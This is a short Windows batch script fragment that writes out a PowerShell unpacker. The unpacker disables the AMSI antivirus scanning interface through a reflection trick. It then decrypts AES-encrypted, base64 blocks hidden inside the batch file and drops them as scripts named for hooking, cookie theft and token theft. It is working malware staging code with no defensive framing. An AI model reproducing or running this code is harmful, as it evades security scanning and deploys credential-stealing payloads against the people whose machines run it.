@echo off
:WRITE_UNPACK
> "%UNPACKPS%" echo $ErrorActionPreference = 'Stop'
>> "%UNPACKPS%" echo try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true) } catch { }
>> "%UNPACKPS%" echo $src = [string]$args[0]
>> "%UNPACKPS%" echo $dir = [string]$args[1]
>> "%UNPACKPS%" echo $key = [Convert]::FromBase64String('DrKnFjM7rXG7CGmepUmDnsPRl7fcIeuBHNGFFTCc46g=')
>> "%UNPACKPS%" echo $iv = [Convert]::FromBase64String('z7Q+euCWEjdYfZ88CeDSpQ==')
>> "%UNPACKPS%" echo if (-not (Test-Path -LiteralPath $src)) { exit 1 }
>> "%UNPACKPS%" echo if (-not (Test-Path -LiteralPath $dir)) { exit 1 }
>> "%UNPACKPS%" echo $lines = [IO.File]::ReadAllLines($src)
>> "%UNPACKPS%" echo $map = [ordered]@{ HOOK = 'hook.ps1'; ENV = 'env.ps1'; PS = 'wallpaper.ps1'; BOUNCE = 'bounce.ps1'; COOK = 'cookies.ps1'; TOKF = 'token.ps1' }
>> "%UNPACKPS%" echo foreach ($n in $map.Keys) {
>> "%UNPACKPS%" echo   $b = '::__ENC_' + $n + '_BEGIN__'
>> "%UNPACKPS%" echo   $e = '::__ENC_' + $n + '_END__'
>> "%UNPACKPS%" echo   $i1 = [Array]::IndexOf($lines, $b)
>> "%UNPACKPS%" echo   $i2 = [Array]::IndexOf($lines, $e)
>> "%UNPACKPS%" echo   if ($i1 -lt 0 -or $i2 -le $i1) { continue }
>> "%UNPACKPS%" echo   $sb = New-Object Text.StringBuilder
>> "%UNPACKPS%" echo   for ($i = $i1 + 1; $i -lt $i2; $i++) { $null = $sb.Append($lines[$i].Substring(2)) }
>> "%UNPACKPS%" echo   $raw = [Convert]::FromBase64String($sb.ToString())
>> "%UNPACKPS%" echo   $a = [Security.Cryptography.Aes]::Create()
>> "%UNPACKPS%" echo   $a.Mode = 'CBC'
>> "%UNPACKPS%" echo   $a.Padding = 'PKCS7'
>> "%UNPACKPS%" echo   $a.Key = $key
>> "%UNPACKPS%" echo   $a.IV = $iv
>> "%UNPACKPS%" echo   $d = $a.CreateDecryptor()
>> "%UNPACKPS%" echo   $p = $d.TransformFinalBlock($raw, 0, $raw.Length)
>> "%UNPACKPS%" echo   [IO.File]::WriteAllBytes((Join-Path $dir $map[$n]), $p)
>> "%UNPACKPS%" echo   $d.Dispose()
>> "%UNPACKPS%" echo   $a.Dispose()
>> "%UNPACKPS%" echo }
>> "%UNPACKPS%" echo exit 0
exit /b

